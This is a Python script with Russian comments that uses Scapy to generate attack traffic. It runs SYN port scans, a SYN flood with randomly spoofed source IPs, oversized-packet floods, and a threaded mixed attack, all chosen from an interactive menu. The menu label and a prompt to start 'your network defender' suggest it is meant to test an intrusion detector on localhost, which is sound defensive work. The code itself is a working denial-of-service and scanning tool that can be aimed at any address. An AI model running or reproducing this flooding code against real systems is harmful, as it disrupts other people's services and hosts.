#!/usr/bin/env python3
import time
import threading
from scapy.all import *
import random

class NetworkAttacker:
    def __init__(self, target_ip='127.0.0.1'):
        self.target_ip = target_ip
        self.running = False

    def port_scan_attack(self, duration=10):
        print("Запуск сканирования портов...")
        start_time = time.time()
        scan_count = 0

        while time.time() - start_time < duration and self.running:
            try:
                # Сканируем случайные порты
                for port in range(1000, 1020):  # 20 портов подряд
                    packet = IP(dst=self.target_ip)/TCP(dport=port, flags='S')
                    send(packet, verbose=0)
                    scan_count += 1
                    time.sleep(0.05)  # Небольшая задержка

                print(f"Отсканировано портов: {scan_count}")
                time.sleep(1)  # Пауза между волнами сканирования

            except Exception as e:
                print(f" Ошибка сканирования: {e}")

        print(f" Сканирование завершено. Всего пакетов: {scan_count}")

    def syn_flood_attack(self, duration=5):
        print("Запуск SYN flood атаки...")
        start_time = time.time()
        packet_count = 0

        while time.time() - start_time < duration and self.running:
            try:
                # Быстрая отправка множества SYN пакетов
                for i in range(50):  # 50 пакетов за раз
                    src_ip = f"10.0.0.{random.randint(1, 254)}"  # Случайные IP
                    packet = IP(src=src_ip, dst=self.target_ip)/TCP(
                        dport=random.randint(80, 8000),
                        flags='S'
                    )
                    send(packet, verbose=0)
                    packet_count += 1

                print(f" Отправлено SYN пакетов: {packet_count}")
                time.sleep(0.1)  #маленькая задержка

            except Exception as e:
                print(f" Ошибка SYN flood: {e}")

        print(f"SYN flood завершен. Всего пакетов: {packet_count}")

    def large_packet_attack(self, duration=5):
        print("Запуск атаки большими пакетами...")
        start_time = time.time()
        packet_count = 0

        while time.time() - start_time < duration and self.running:
            try:
                large_data = b'X' * 3000  # 3000 байт
                packet = IP(dst=self.target_ip)/TCP(dport=80)/Raw(load=large_data)
                send(packet, verbose=0)
                packet_count += 1

                print(f"Отправлен пакет #{packet_count} (3000 байт)")
                time.sleep(0.5)  # Отправляем каждые 0.5 секунд
            except Exception as e:
                print(f"Ошибка отправки большого пакета: {e}")

        print(f"Атака большими пакетами завершена. Всего пакетов: {packet_count}")

    def mixed_attack(self, duration=15):
        print("⚡ Запуск смешанной атаки (все виды)...")
        start_time = time.time()

        def port_scan():
            scan_count = 0
            while time.time() - start_time < duration and self.running:
                for port in range(2000, 2010):
                    packet = IP(dst=self.target_ip)/TCP(dport=port, flags='S')
                    send(packet, verbose=0)
                    scan_count += 1
                time.sleep(2)

        def syn_flood():
            flood_count = 0
            while time.time() - start_time < duration and self.running:
                for i in range(20):
                    src_ip = f"192.168.1.{random.randint(100, 200)}"
                    packet = IP(src=src_ip, dst=self.target_ip)/TCP(dport=80, flags='S')
                    send(packet, verbose=0)
                    flood_count += 1
                time.sleep(0.3)

        def large_packets():
            large_count = 0
            while time.time() - start_time < duration and self.running:
                large_data = b'Y' * 2500
                packet = IP(dst=self.target_ip)/TCP(dport=443)/Raw(load=large_data)
                send(packet, verbose=0)
                large_count += 1
                time.sleep(1)

        # Запускаем все атаки в отдельных потоках
        threads = []
        for attack in [port_scan, syn_flood, large_packets]:
            thread = threading.Thread(target=attack)
            thread.start()
            threads.append(thread)

        # Ждем завершения
        for thread in threads:
            thread.join()

        print("Смешанная атака завершена")

class AttackController:
    def __init__(self):
        self.attacker = NetworkAttacker()
        self.show_menu()

    def show_menu(self):
        while True:
            print("ТЕСТОВЫЙ АТАКУЮЩИЙ - ВЫБЕРИТЕ АТАКУ")
            print("1. Сканирование портов (10 секунд)")
            print("2. SYN Flood атака (5 секунд)") 
            print("3. Большие пакеты (5 секунд)")
            print("4. Смешанная атака (15 секунд)")
            print("0. Выход")
            choice = input("Выберите атаку (0-5): ").strip()
            if choice == '0':
                print("Выход...")
                break
            elif choice == '1':
                self.run_attack(self.attacker.port_scan_attack)
            elif choice == '2':
                self.run_attack(self.attacker.syn_flood_attack)
            elif choice == '3':
                self.run_attack(self.attacker.large_packet_attack)
            elif choice == '4':
                self.run_attack(self.attacker.mixed_attack)
            elif choice == '5':
                self.run_all_attacks()
            else:
                print(" Неверный выбор!")

    def run_attack(self, attack_function):
        """Запуск одной атаки"""
        self.attacker.running = True
        attack_function()
        self.attacker.running = False

    def run_all_attacks(self):
        """Запуск всех атак последовательно"""
        print("\n Запуск всех атак последовательно...")

        attacks = [
            ("Сканирование портов", self.attacker.port_scan_attack),
            ("SYN Flood", self.attacker.syn_flood_attack),
            ("Большие пакеты", self.attacker.large_packet_attack),
            ("Смешанная атака", self.attacker.mixed_attack)
        ]

        for name, attack in attacks:
            print(f"\nНачинаем: {name}")
            print("Запустите ваш сетевой защитник и следите за обнаружением...")
            input("Нажмите Enter чтобы начать атаку...")

            self.attacker.running = True
            attack()
            self.attacker.running = False

            print(f"{name} завершена")
            time.sleep(2)  # Пауза между атаками

if __name__ == "__main__":
    controller = AttackController()
